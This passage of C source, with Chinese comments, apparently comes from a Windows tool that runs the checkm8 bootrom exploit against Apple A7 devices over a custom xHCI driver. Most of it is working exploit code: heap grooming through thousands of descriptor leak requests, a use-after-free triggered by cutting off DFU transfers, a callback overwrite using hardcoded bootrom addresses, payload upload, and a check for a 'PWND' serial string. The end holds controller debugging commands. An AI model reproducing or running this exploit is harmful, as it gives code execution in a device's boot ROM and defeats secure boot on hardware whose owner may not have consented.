        a7_put64(p + 16, 0x1800E1000ULL - hbodysz - hsz);      /* payload_dest */
        a7_put64(p + 24, 0x180086CA0ULL);                      /* dfu_handle_bus_reset */
        a7_put64(p + 32, 0x180086C70ULL);                      /* dfu_handle_request */
        a7_put64(p + 40, (unsigned long long)(psz + body));    /* payload_off */
        a7_put64(p + 48, (unsigned long long)(hbodysz + hsz)); /* payload_sz */
        a7_put64(p + 56, 0x10000ED50ULL);                      /* memcpy_addr */
        a7_put64(p + 64, 0x180086CDCULL);                      /* gUSBSerialNumber */
        a7_put64(p + 72, 0x10000BFECULL);                      /* usb_create_string_descriptor */
        a7_put64(p + 80, 0x180080562ULL);                      /* usb_serial_number_string_descriptor */
        a7_put64(p + 88, 0x100005CE0ULL);                      /* patch_addr */
        off += body;

        memcpy(data + off, g_a7_handler, hbodysz); off += hbodysz;

        p = data + off;
        a7_put64(p + 0,  0x10000CFB4ULL);   /* handle_interface_request */
        a7_put64(p + 8,  0x180380000ULL);   /* insecure_memory_base */
        a7_put64(p + 16, 0x6578656365786563ULL);  /* EXEC_MAGIC */
        a7_put64(p + 24, 0x646F6E65646F6E65ULL);  /* DONE_MAGIC */
        a7_put64(p + 32, 0x6D656D636D656D63ULL);  /* MEMC_MAGIC */
        a7_put64(p + 40, 0x10000ED50ULL);   /* memcpy_addr */
        a7_put64(p + 48, 0x10000CC78ULL);   /* usb_core_do_transfer */
        off += hsz;

        printf("  patch 数据 %d 字节\n", off);

        /* overwrite：0x30，callback 在 +0x20。
           gaster 用"返回 STALL"当确认信号，但那只是确认 —— 如果数据阶段已经发出去、
           只有状态阶段没应答，我们这边同样会拿到 4(Transaction Error)。
           所以这里不把 6 当硬门槛：6 最好，1/4 也继续发 patch 试试。 */
        ZeroMemory(ow, sizeof(ow));
        a7_put64(ow + 0x20, 0x180380000ULL);
        if (getenv("A7_SKIP_OW")) {
            /* 对照实验：跳过 overwrite，看喷完之后设备还能不能正常收 DNLOAD */
            printf("  [对照] 跳过 overwrite\n");
        } else if (getenv("A7_ASYNC_OW")) {
            /* 只发 SETUP+DATA、不收状态阶段：设备不会 STALL，也就不会把 EP0 关死 */
            g_asyncDataLen = 0x30;
            cc = async_ctrl(0x02, 3, 0, 0x80, 0x30, ow, 1500, &sent);
            g_asyncDataLen = 0;
            printf("  overwrite(async) cc=%lu sent=0x%lX\n", cc, sent);
        } else {
            for (i = 0; i < 2; i++) {
                cc = 0;
                do_ctrl_out(0x02, 3, 0, 0x80, 0x30, ow, &cc);
                printf("  overwrite #%d cc=%lu %s\n", i + 1, cc,
                       cc == 6 ? "(STALL，最理想)" : (cc == 1 ? "(成功)" : (cc == 4 ? "(Transaction Error)" : "")));
                if (cc == 6 || cc == 1) break;
                Sleep(150);
            }
        }
        if (!getenv("A7_SKIP_OW") && !getenv("A7_ASYNC_OW") && cc != 6 && cc != 1 && cc != 4) {
            printf("  overwrite 彻底没反应，停\n");
            return 5;
        }

        /* 分诊：overwrite 之后到底是"设备不理人"还是"我们主机端点坏了" */
        if (!getenv("A7_SKIP_OW")) {
            unsigned long d2[2] = {0, 0};
            unsigned long cf1 = 0, cf2 = 0;
            ioctl(IMAG_XHCI_NOOP, NULL, 0, d2, sizeof(d2), NULL);
            printf("  主机 noop cc=%lu\n", d2[0]);

            /* 主动清 EP0 的 halt：USB 规范说 STALL 之后下一个 SETUP 会自动清，
               但这颗 bootrom 显然没照做。ClearFeature(HALT) 是标准请求，
               由 USB 核处理，不经过 DFU 状态机，理论上能救。 */
            do_ctrl_out(0x02, 1, 0, 0x80, 0, NULL, &cf1);
            do_ctrl_out(0x02, 1, 0, 0x00, 0, NULL, &cf2);
            printf("  ClearFeature(EP80)=%lu (EP00)=%lu\n", cf1, cf2);
            {
                unsigned char pb[8];
                unsigned long pc2 = 0;
                ZeroMemory(pb, sizeof(pb));
                do_ctrl(0xA1, 3, 0, 0, 6, pb, &pc2);
                printf("  状态探针 cc=%lu state=%d\n", pc2, (int)pb[4]);
            }
            /* 端点还认不认 02/03？这是喷的时候唯一还有反应的请求 */
            {
                unsigned long pc4 = 0;
                do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &pc4);
                printf("  02/03 探针 cc=%lu\n", pc4);
            }
            {
                unsigned char dd[18];
                unsigned long pc3 = 0;
                ZeroMemory(dd, sizeof(dd));
                do_ctrl(0x80, 6, 0x0100, 0, 18, dd, &pc3);
                printf("  标准 GET_DESCRIPTOR cc=%lu  %02X%02X\n", pc3, dd[0], dd[1]);
                /* 只有彻底没救时才复位（会冲掉漏洞效果） */
                if (pc3 != 1 && cc == 6) {
                    printf("  端口复位救 EP0（会丢失效果，仅用于继续调试）...\n");
                    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
                    Sleep(400);
                    printf("  复位后状态=%d\n", a7_dfu_state());
                }
            }
        }

        /* patch 数据：超时提到 5 秒 —— 万一设备是在"跳转途中"，需要时间缓过来 */
        g_ctrl_to = 5000;
        if (getenv("A7_ASYNC_PATCH")) {
            /* 只发 SETUP+DATA、不发状态阶段：被 halt 的是 EP0-IN（状态阶段是 IN），
               数据阶段是 OUT，理论上能进去。 */
            for (i = 0; i < off; i += 0x800) {
                int n = off - i;
                if (n > 0x800) n = 0x800;
                g_asyncDataLen = (unsigned long)n;
                cc = async_ctrl(0x21, 1, 0, 0, n, data + i, 2500, &sent);
                g_asyncDataLen = 0;
                printf("  dnload(async) %d/%d cc=%lu sent=0x%lX\n", i + n, off, cc, sent);
            }
        } else
        for (i = 0; i < off; i += 0x800) {
            int n = off - i;
            if (n > 0x800) n = 0x800;
            do_ctrl_out(0x21, 1, 0, 0, n, data + i, &cc);
            printf("  dnload %d/%d cc=%lu\n", i + n, off, cc);
            if (cc != 1) return 6;
        }
        do_ctrl_out(0x21, 1, 0, 0, 16, zeros, &cc);   /* 16 字节后缀 */
        do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);     /* 零长度 */
        printf("  manifest 状态: %d %d %d\n", a7_dfu_state(), a7_dfu_state(), a7_dfu_state());
    }

    /* ---------------- 验收 ---------------- */
    Sleep(300);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  之后串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  OK: pwned\n"); return 0; }
    printf("  未 pwned\n");
    return 7;
}

/* ================= A7：checkra1n / iPwnder32 路线 =================
   和 gaster 路线最大的区别：
     · 02/03 (SET_FEATURE HALT) **只发一次**，不是喷 7936 次
     · 真正的堆塑形是 GET_DESCRIPTOR(0x40) 泄漏循环（和 A6 同一个原语）
     · overwrite 用 00/00（标准请求）而不是 02/03
     · UaF 触发在复位**之前**，复位后再 stall + leak
   参考：LukeZGD/iPwnder32 的 checkm8_exploit（GPL-3.0，这里只借鉴流程，代码是本项目自写）*/

static int a7c_pwn(unsigned long port, int leak, int truncUs)
{
    unsigned long die[2], cc = 0, sent = 0;
    static unsigned char zeros[0x800];
    static unsigned char data[0x900];
    unsigned char ow[0x30];
    unsigned char lb[0x40];
    char ser[256];
    int i, ok;
    int body, hsz, psz, hbodysz, off;
    unsigned char *p;

    if (leak <= 0)   leak = 1000;
    if (truncUs <= 0) truncUs = 100;

    ZeroMemory(zeros, sizeof(zeros));
    ZeroMemory(data, sizeof(data));
    die[0] = port; die[1] = 0x103;

    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(250);
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser);
    if (!strstr(ser, "CPID:8960")) { printf("  不是 A7\n"); return 1; }
    if (strstr(ser, "PWND:["))     { printf("  已经 pwned\n"); return 0; }

    /* ---- 1. 触发 UaF：0x800 字节，只等 truncUs 就掐断 ---- */
    printf("[1/6] UaF 触发 (0x800, 掐断 %dµs)\n", truncUs);
    g_asyncDataLen = 0x800;
    cc = async_ctrl(0x21, 1, 0, 0, 0x800, zeros, truncUs, &sent);
    g_asyncDataLen = 0;
    printf("  cc=%lu sent=0x%lX\n", cc, sent);

    /* ---- 2. 清计数器 ---- */
    do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
    printf("[2/6] CLR_STATUS cc=%lu\n", cc);

    /* ---- 3. 等 500ms 让它把 UaF 变成悬空指针 ---- */
    Sleep(500);

    /* ---- 4. 复位 + 重连 ---- */
    printf("[3/6] 复位重连\n");
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);

    /* ---- 5. 02/03 只发一次 ---- */
    if (getenv("A7C_NOSTALL")) {
        printf("[4/6] 跳过 stall\n");
    } else {
        do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
        printf("[4/6] stall(一次) cc=%lu\n", cc);
    }

    /* ---- 6. 泄漏循环 ---- */
    printf("[5/6] leak × %d\n", leak);
    ok = 0;
    for (i = 0; i < leak; i++) {
        cc = 0;
        ZeroMemory(lb, sizeof(lb));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
        if (i == 0) printf("  第一次 leak cc=%lu 前4字节=%02X %02X %02X %02X\n",
                           cc, lb[0], lb[1], lb[2], lb[3]);
        if (cc == 1) ok++;
        if ((i % 250) == 249) printf("  %d 次，成功 %d\n", i + 1, ok);
        if (cc != 1 && i > 20) { printf("  第 %d 次开始失败，停\n", i); break; }
    }
    printf("  leak 完成：%d/%d 成功\n", ok, leak);
    if (ok < 20) { printf("  设备没在配合，退出\n"); return 4; }

    /* ---- 7. 组 payload（和 gaster 同一份布局）---- */
    body    = g_a7_notA9_sz;                  /* 104 */
    hsz     = g_a7_handler_struct_sz;         /* 56 */
    psz     = (int)sizeof(g_a7_payload_notA9) - body;
    hbodysz = (int)sizeof(g_a7_handler) - hsz;
    off = 0;
    memcpy(data + off, g_a7_payload_notA9, psz); off += psz;

    p = data + off;
    memcpy(p, " PWND:[checkm8]", 15);
    a7_put64(p + 16, 0x1800E1000ULL - hbodysz - hsz);
    a7_put64(p + 24, 0x180086CA0ULL);
    a7_put64(p + 32, 0x180086C70ULL);
    a7_put64(p + 40, (unsigned long long)(psz + body));
    a7_put64(p + 48, (unsigned long long)(hbodysz + hsz));
    a7_put64(p + 56, 0x10000ED50ULL);
    a7_put64(p + 64, 0x180086CDCULL);
    a7_put64(p + 72, 0x10000BFECULL);
    a7_put64(p + 80, 0x180080562ULL);
    a7_put64(p + 88, 0x100005CE0ULL);
    off += body;

    memcpy(data + off, g_a7_handler, hbodysz); off += hbodysz;
    p = data + off;
    a7_put64(p + 0,  0x10000CFB4ULL);
    a7_put64(p + 8,  0x180380000ULL);
    a7_put64(p + 16, 0x6578656365786563ULL);
    a7_put64(p + 24, 0x646F6E65646F6E65ULL);
    a7_put64(p + 32, 0x6D656D636D656D63ULL);
    a7_put64(p + 40, 0x10000ED50ULL);
    a7_put64(p + 48, 0x10000CC78ULL);
    off += hsz;

    /* ---- 8. overwrite：00/00 + 0x30 字节 ---- */
    ZeroMemory(ow, sizeof(ow));
    a7_put64(ow + 0x20, 0x180380000ULL);
    cc = 0;
    do_ctrl_out(0x00, 0x00, 0, 0, 0x30, ow, &cc);
    printf("[6/6] overwrite(00/00) cc=%lu\n", cc);
    /* 写进去了没有？再问一次状态：还能答说明写可能没落到活对象上 */
    printf("  overwrite 后状态探针 cc=%d\n", a7_dfu_state());

    /* ---- 9. 传 payload ---- */
    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, off, data, &cc);
    printf("  payload %d 字节 cc=%lu\n", off, cc);

    if (!getenv("A7C_NOCOMMIT")) {
        /* 按 DFU 的规矩把这次下载"提交"：16 字节后缀 + 零长度 + 三次状态 */
        do_ctrl_out(0x21, 1, 0, 0, 16, zeros, &cc);
        printf("  suffix cc=%lu\n", cc);
        do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
        printf("  零长度 cc=%lu\n", cc);
        printf("  manifest: %d %d %d\n", a7_dfu_state(), a7_dfu_state(), a7_dfu_state());
    }

    Sleep(150);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  之后串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  OK: pwned\n"); return 0; }
    return 7;
}

/* ============ A7 / checkra1n 完整流程（照 iPwnder32 get_exploit_configuration 参数）============
   A7(0x8960): large_leak=7936, hole=0, overwrite_offset=0x580, overwrite_len=0x30
   两阶段：
     阶段A 塑形：02/03 一次 → 500ms → 7936×leak(0x40) → no_leak(0x41) → 复位
     阶段B 利用：async UaF → CLR_STATUS → 500ms → 复位 → 02/03 一次 → 1×leak
                 → overwrite(0x5B0, blob@0x580) → payload → 复位 → 检查
   注意：iPwnder32 是 GPL-3.0，这里只借鉴参数与流程，代码为本项目自写。 */

#define A7_LEAK_N      7936
#define A7_OW_OFF      0x580
#define A7_OW_LEN      0x30

static int a7x_pwn(unsigned long port)
{
    unsigned long die[2], cc = 0, sent = 0;
    static unsigned char zeros[0x800];
    static unsigned char owbuf[A7_OW_OFF + A7_OW_LEN + 0x10];
    static unsigned char data[0x900];
    unsigned char lb[0x40];
    char ser[256];
    int i, ok, off, body, hsz, psz, hbodysz;
    unsigned char *p;

    ZeroMemory(zeros, sizeof(zeros));
    ZeroMemory(owbuf, sizeof(owbuf));
    ZeroMemory(data, sizeof(data));
    die[0] = port; die[1] = 0x103;

    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    /* 上一轮失败会停在 5（DNLOAD-IDLE）：零长度收尾 → 复位，回到干净的 2 */
    {
        int st = a7_dfu_state(), k;
        if (st == 5) {
            do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
            Sleep(200);
            for (k = 0; k < 5; k++) { st = a7_dfu_state(); if (st == 8) break; Sleep(100); }
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
            Sleep(350);
        }
    }
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser);
    if (!strstr(ser, "CPID:8960")) { printf("  不是 A7\n"); return 1; }
    if (strstr(ser, "PWND:["))     { printf("  已经 pwned\n"); return 0; }

    /* ================= 阶段 A：堆塑形 ================= */
    printf("[A1] 复位完成，发 02/03\n");
    if (!getenv("A7X_NOSTALL")) do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("     cc=%lu，立刻复位（模拟 macOS 的 ClearPipeStall）\n", cc);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    printf("     复位后状态=%d，再等 500ms\n", a7_dfu_state());
    Sleep(500);

    printf("[A2] leak × %d\n", A7_LEAK_N);
    ok = 0;
    for (i = 0; i < A7_LEAK_N; i++) {
        cc = 0;
        ZeroMemory(lb, sizeof(lb));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
        if (i == 0) printf("     第1次 cc=%lu 数据=%02X %02X %02X %02X\n", cc, lb[0], lb[1], lb[2], lb[3]);
        if (cc == 1) ok++;
        if ((i % 2000) == 1999) printf("     %d 次\n", i + 1);
        if (cc != 1 && i > 5) { printf("     第 %d 次失败(cc=%lu)，停\n", i, cc); break; }
    }
    printf("     成功 %d/%d\n", ok, A7_LEAK_N);
    if (ok < A7_LEAK_N) return 4;

    printf("[A3] no_leak(0x41)\n");
    ZeroMemory(lb, sizeof(lb));
    do_ctrl(0x80, 6, 0x0304, 0x040A, 0x41, lb, &cc);
    printf("     cc=%lu\n", cc);

    /* ================= 阶段 B：利用 ================= */
    printf("[B1] 复位重连\n");
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);

    printf("[B2] UaF 触发（0x800, 100µs）\n");
    g_asyncDataLen = 0x800;
    cc = async_ctrl(0x21, 1, 0, 0, 0x800, zeros, 100, &sent);
    g_asyncDataLen = 0;
    printf("     cc=%lu sent=0x%lX\n", cc, sent);

    do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
    printf("[B3] CLR_STATUS cc=%lu\n", cc);
    Sleep(500);

    printf("[B4] 复位重连\n");
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);

    if (!getenv("A7X_NOSTALL")) do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("[B5] 02/03 cc=%lu，立刻复位\n", cc);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);
    printf("     复位后状态=%d\n", a7_dfu_state());

    ZeroMemory(lb, sizeof(lb));
    do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
    printf("[B6] leak×1 cc=%lu\n", cc);

    /* ---------- overwrite：0x5B0 总长，blob 放在 0x580 ---------- */
    a7_put64(owbuf + A7_OW_OFF + 0x20, 0x180380000ULL);
    printf("[B7] overwrite %d 字节（blob@0x%X）\n", A7_OW_OFF + A7_OW_LEN, A7_OW_OFF);
    cc = 0;
    do_ctrl_out(0x00, 0x00, 0, 0, A7_OW_OFF + A7_OW_LEN, owbuf, &cc);
    printf("     cc=%lu\n", cc);
    printf("     之后状态=%d\n", a7_dfu_state());

    /* ---------- payload（checkra1n 版，928 字节，带 14 处地址补丁和两段跳板）---------- */
    memcpy(data, g_a7c_payload, sizeof(g_a7c_payload));
    off = (int)sizeof(g_a7c_payload);

    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, off, data, &cc);
    printf("[B8] payload %d 字节 cc=%lu\n", off, cc);

    Sleep(150);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(500);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  之后串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  >>> OK: pwned <<<\n"); return 0; }
    return 7;
}

/* ============ A7 / checkra1n 严格流程（不看返回值，不放复位）============
   关键认识：SET_FEATURE(HALT) 之后 EP0-IN 被锁，设备仍然会处理 SETUP 并分配缓冲区，
   只是回不了数据，我们这边看到的是超时。参考实现从不检查返回值，
   所以这里也全部忽略 —— 一堆"失败"的请求其实都完成了它们的堆操作。 */

static int a7x2_pwn(unsigned long port)
{
    unsigned long die[2], cc = 0, sent = 0;
    static unsigned char zeros[0x800];
    static unsigned char owbuf[A7_OW_OFF + A7_OW_LEN + 0x10];
    static unsigned char data[0xA00];
    unsigned char lb[0x40];
    char ser[256];
    int i, ok, off;
    DWORD t0;

    ZeroMemory(zeros, sizeof(zeros));
    ZeroMemory(owbuf, sizeof(owbuf));
    ZeroMemory(data, sizeof(data));
    die[0] = port; die[1] = 0x103;

    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser);
    if (!strstr(ser, "CPID:8960")) { printf("  不是 A7\n"); return 1; }
    if (strstr(ser, "PWND:["))     { printf("  已经 pwned\n"); return 0; }

    /* ---------- 阶段 A：塑形（全部忽略返回值）---------- */
    printf("[A] 02/03 → 500ms → 7936 leak → no_leak\n");
    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("    02/03 cc=%lu\n", cc);
    Sleep(500);

    ok = 0; t0 = GetTickCount();
    g_ctrl_to = 2;                 /* 参考实现用 1ms：超时是常态，别等 1.5 秒 */
    for (i = 0; i < A7_LEAK_N; i++) {
        cc = 0;
        ZeroMemory(lb, sizeof(lb));
        do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
        if (cc == 1) ok++;
        if ((i % 2000) == 1999)
            printf("    %d 次（成功 %d，耗时 %lu ms）\n", i + 1, ok, GetTickCount() - t0);
    }
    printf("    完成：成功 %d/%d\n", ok, A7_LEAK_N);

    ZeroMemory(lb, sizeof(lb));
    do_ctrl(0x80, 6, 0x0304, 0x040A, 0x41, lb, &cc);
    printf("    no_leak cc=%lu\n", cc);
    g_ctrl_to = 1500;

    /* ---------- 复位（参考实现有这一步）---------- */
    printf("[B] 复位 → UaF\n");
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);

    g_asyncDataLen = 0x800;
    cc = async_ctrl(0x21, 1, 0, 0, 0x800, zeros, 100, &sent);
    g_asyncDataLen = 0;
    printf("    UaF cc=%lu sent=0x%lX\n", cc, sent);

    do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
    printf("    CLR_STATUS cc=%lu\n", cc);
    Sleep(500);

    /* ---------- 又一次复位（参考实现有）---------- */
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);

    /* ---------- 收尾：02/03 → 1 次 leak → overwrite → payload ---------- */
    printf("[C] 02/03 → leak×1 → overwrite → payload\n");
    do_ctrl_out(0x02, 3, 0, 0x80, 0, NULL, &cc);
    printf("    02/03 cc=%lu\n", cc);

    ZeroMemory(lb, sizeof(lb));
    do_ctrl(0x80, 6, 0x0304, 0x040A, 0x40, lb, &cc);
    printf("    leak×1 cc=%lu\n", cc);

    a7_put64(owbuf + A7_OW_OFF + 0x20, 0x180380000ULL);
    cc = 0;
    do_ctrl_out(0x00, 0x00, 0, 0, A7_OW_OFF + A7_OW_LEN, owbuf, &cc);
    printf("    overwrite cc=%lu\n", cc);

    memcpy(data, g_a7c_payload, sizeof(g_a7c_payload));
    off = (int)sizeof(g_a7c_payload);
    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, off, data, &cc);
    printf("    payload %d 字节 cc=%lu\n", off, cc);

    /* ---------- 收尾 ---------- */
    Sleep(150);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(500);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  之后串号: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  >>> OK: pwned <<<\n"); return 0; }
    return 7;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    SetConsoleOutputCP(65001);      /* 中文输出不乱码（cmd 默认 936） */
    h = CreateFileA("\\\\.\\ImagXhci", GENERIC_READ | GENERIC_WRITE, 0, NULL,
                    OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        /* 面向普通用户：说人话，不要让人对着 0x5 猜 */
        printf("\n  驱动没有就绪（可能是未安装、未接管控制器，或没有以管理员运行）。\n"
               "  请先运行同目录下的「安装驱动并接管.bat」，然后重新运行本程序。\n"
               "  (技术信息: OPEN FAIL err=%lu)\n", GetLastError());
        return 1;
    }

    int r = ioctl(IMAG_XHCI_INIT, NULL, 0, NULL, 0, NULL);
    if (r) {
        printf("\n  驱动已打开但初始化失败（rc=%d）。\n"
               "  通常是控制器被别的程序占用，或需要重新插拔设备后再试。\n", r);
        return 1;
    }

    INFO info;
    ZeroMemory(&info, sizeof(info));
    r = ioctl(IMAG_XHCI_INFO, NULL, 0, &info, sizeof(info), NULL);
    if (r) { printf("INFO rc=%d\n", r); return 1; }

    /* 以 imagpwn.exe 双击运行时（没有参数）默认就是"自动检测 + pwn" */
    {
        static char *gv[2] = { (char *)"imagpwn", (char *)"go" };
        if (argc == 1 && strstr(argv[0], "imagpwn")) { argv = gv; argc = 2; }
    }

    if (argc > 2 && strcmp(argv[1], "rd") == 0) {
        unsigned long off = strtoul(argv[2], NULL, 0);
        printf("RD 0x%lX = 0x%08lX\n", off, rdreg(off));
        return 0;
    }

    if (argc > 3 && strcmp(argv[1], "wr") == 0) {
        unsigned long args[2];
        args[0] = strtoul(argv[2], NULL, 0);
        args[1] = strtoul(argv[3], NULL, 0);
        r = ioctl(IMAG_XHCI_WRREG, args, sizeof(args), NULL, 0, NULL);
        printf("WR 0x%lX <- 0x%08lX rc=%d\n", args[0], args[1], r);
        return 0;
    }

    unsigned long caplen = rdreg(0x00) & 0xFF;
    if (!(argc > 1 && (strcmp(argv[1], "go") == 0 || strcmp(argv[1], "pwn") == 0))) {
        printf("MaxSlots=%lu MaxPorts=%lu caplen=%lu Scratchpads=%lu\n", info.MaxSlots, info.MaxPorts, caplen, info.MaxScratch);
        printf("CmdRing=%08lX EvtRing=%08lX Dcba=%08lX\n", info.CmdRingLo, info.EvtRingLo, info.DcbaLo);
        printf("CRCR@init=%08lX CRCR@now=%08lX USBSTS=%08lX\n", info.CrcrAtInit, info.CrcrNow, info.UsbStsNow);
    }

    if (argc > 2 && strcmp(argv[1], "setaddr") == 0) {
        unsigned long a = (unsigned long)atoi(argv[2]);
        r = ioctl(IMAG_XHCI_SETADDR, &a, sizeof(a), NULL, 0, NULL);
        printf("SETADDR %lu rc=%d\n", a, r);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "stopep") == 0) {
        unsigned long d7[2] = {0, 0};
        r = ioctl(IMAG_XHCI_STOPEP, NULL, 0, d7, sizeof(d7), NULL);
        printf("STOPEP cc=%lu\n", d7[0]);
        if (d7[0] == 1) printf("  => controller knows the endpoint\n");
        else if (d7[0] == 19) printf("  => Context State Error: endpoint state wrong\n");
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "caps") == 0) {
        unsigned long cap[40] = {0};
        r = ioctl(IMAG_XHCI_CAPS, NULL, 0, cap, sizeof(cap), NULL);
        printf("CAPS rc=%d\n", r);
        const char *names[] = {"(none)","USB Legacy Support","Supported Protocol","Ext Power Mgmt",
                               "IO Virtualization","Msg Interrupt","Local Mem","USB Debug",
                               "Ext Cap 8","Ext Cap 9","Ext Cap 10"};
        for (int i = 0; i + 1 < 40 && cap[i] != 0xFFFFFFFF; i += 2) {
            unsigned long id = cap[i+1] & 0xFF, nx = (cap[i+1] >> 8) & 0xFF;
            printf("  off=%04lX val=%08lX id=%lu %s next=%lu\n",
                   cap[i], cap[i+1], id, id < 11 ? names[id] : "?", nx);
        }
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "probe") == 0) {
        unsigned long d6[2] = {0, 0};
        r = ioctl(IMAG_XHCI_PROBE, NULL, 0, d6, sizeof(d6), NULL);
        printf("PROBE setTRDeq cc=%lu  disableSlot cc=%lu\n", d6[0], d6[1]);
        if (d6[0] == 11) printf("  => slot NOT enabled\n");
        else if (d6[0] == 1) printf("  => slot OK\n");
        return 0;
    }

    if (argc > 1 && (strcmp(argv[1], "bsr0") == 0 || strcmp(argv[1], "bsr1") == 0)) {
        unsigned long v = (argv[1][3] == '1') ? 1 : 0;
        r = ioctl(IMAG_XHCI_SETBSR, &v, sizeof(v), NULL, 0, NULL);
        printf("BSR=%lu rc=%d\n", v, r);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "evalctx") == 0) {
        unsigned long d5[2] = {0, 0};
        r = ioctl(IMAG_XHCI_EVALCTX, NULL, 0, d5, sizeof(d5), NULL);
        printf("EVALCTX rc=%d cc=%lu nt=%08lX\n", r, d5[0], d5[1]);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "cfgep") == 0) {
        unsigned long d4[2] = {0, 0};
        r = ioctl(IMAG_XHCI_CFGEP, NULL, 0, d4, sizeof(d4), NULL);
        printf("CFGEP rc=%d cc=%lu nt=%08lX\n", r, d4[0], d4[1]);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "cmdtest") == 0) {
        unsigned long d3[2] = {0, 0};
        r = ioctl(IMAG_XHCI_CMDTEST, NULL, 0, d3, sizeof(d3), NULL);
        printf("CMDTEST(no doorbell) rc=%d cc=%lu slot=%lu\n", r, d3[0], d3[1]);
        if (r == 0 && d3[0] == 1) printf("  => auto-poll! doorbell may be useless\n");
        else printf("  => doorbell is required\n");
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "noop") == 0) {
        unsigned long d2[2] = {0, 0};
        r = ioctl(IMAG_XHCI_NOOP, NULL, 0, d2, sizeof(d2), NULL);
        printf("NOOP rc=%d cc=%lu evtType=%lu\n", r, d2[0], d2[1]);
        if (d2[0] == 1) printf("  ✓ 环/门铃/端点都正常 —— 问题在控制传输内容或设备\n");
        else if (d2[0] == 0xFFFF0000ul) printf("  X 完全没事件 —— EP0 端点没运行\n");
        else printf("  ? cc=0x%lX evtType=%lu\n", d2[0], d2[1]);
        return 0;
    }

    if (argc > 1 && strcmp(argv[1], "dump") == 0) {
        unsigned char buf[640];
        DWORD g = 0;
        r = ioctl(IMAG_XHCI_DUMP, NULL, 0, buf, sizeof(buf), &g);
        printf("DUMP rc=%d bytes=%lu\n", r, g);
        if (r) return 1;
        for (int i = 0; i < 64; i++) {
            if (i % 16 == 0) printf("  CMD +%02X:", i);
            printf(" %02X", buf[i]);
            if (i % 16 == 15) printf("\n");
        }
        for (int i = 64; i < 128; i++) {
            if ((i - 64) % 16 == 0) printf("  EVT +%02X:", i - 64);
            printf(" %02X", buf[i]);
            if ((i - 64) % 16 == 15) printf("\n");
        }
        for (int i = 160; i < 224; i++) {
            if ((i - 160) % 16 == 0) printf("  EP0 +%02X:", i - 160);
            printf(" %02X", buf[i]);
            if ((i - 160) % 16 == 15) printf("\n");
        }
        for (int i = 224; i < 288; i++) {
            if ((i - 224) % 16 == 0) printf("  DEV +%02X:", i - 224);
            printf(" %02X", buf[i]);
            if ((i - 224) % 16 == 15) printf("\n");
        }
        for (int i = 288; i < 416; i++) {
            if ((i - 288) % 16 == 0) printf("  IN +%02X:", i - 288);
            printf(" %02X", buf[i]);
            if ((i - 288) % 16 == 15) printf("\n");
        }
